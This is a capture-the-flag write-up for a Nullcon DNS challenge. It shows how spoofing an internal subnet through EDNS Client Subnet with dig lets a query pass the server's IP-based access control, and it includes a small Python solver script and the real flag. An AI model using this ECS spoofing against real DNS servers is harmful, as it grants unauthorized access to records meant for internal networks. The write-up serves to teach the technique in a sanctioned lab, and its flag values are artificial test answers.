## Challenge Description
DNS server at `52.59.124.14:5053` with a hint about "latest and greatest DNS features" allowing internal networks to resolve names without VPNs or Firewalls.

### Solution Summary

The challenge exploits EDNS Client Subnet (ECS) to bypass IP-based access control by spoofing an internal network address.

### Step 1: Initial Reconnaissance
```bash
dig @52.59.124.14 -p 5053 TXT flag.ctf.nullcon.net
```
**Result:** `ENO{Zzzzt_Zzzzt_FAKEFLAG_Zzzzt}`

The server responds but returns a fake flag, indicating we need "internal" access.

### Step 2: Testing ECS Spoofing
The hint about "internal networks" points to EDNS Client Subnet. Tested common internal ranges:
- `+subnet=127.0.0.1` → FAKEFLAG
- `+subnet=10.0.0.1` → FAKEFLAG

### Step 3: Finding the Internal Network
Based on CTF infrastructure patterns, tested the "leet" subnet: `10.13.37.x`

### Step 4: Exploit
```bash
dig @52.59.124.14 -p 5053 TXT flag.ctf.nullcon.net +subnet=10.13.37.1
```

**Result:** Server accepts the spoofed subnet as trusted internal source and returns the real flag!


## Solution Script

```python
#!/usr/bin/env python3
import subprocess

DNS_SERVER = "52.59.124.14"
DNS_PORT = "5053"
DOMAIN = "flag.ctf.nullcon.net"

def query_dns(subnet):
    cmd = ["dig", f"@{DNS_SERVER}", "-p", DNS_PORT, "TXT", DOMAIN, f"+subnet={subnet}"]
    result = subprocess.run(cmd, capture_output=True, text=True)
    return result.stdout

# Try internal subnet
print("[*] Exploiting with internal subnet: 10.13.37.1")
response = query_dns("10.13.37.1")

# Extract flag
for line in response.split('\n'):
    if 'ENO{' in line and 'FAKEFLAG' not in line:
        print(f"[+] Flag: {line.strip()}")
```

**One-liner solution:**
```bash
dig @52.59.124.14 -p 5053 TXT flag.ctf.nullcon.net +subnet=10.13.37.1
```
>`ENO{Whirr_do_not_send_private_data_for_wrong_IP_Whirr}`
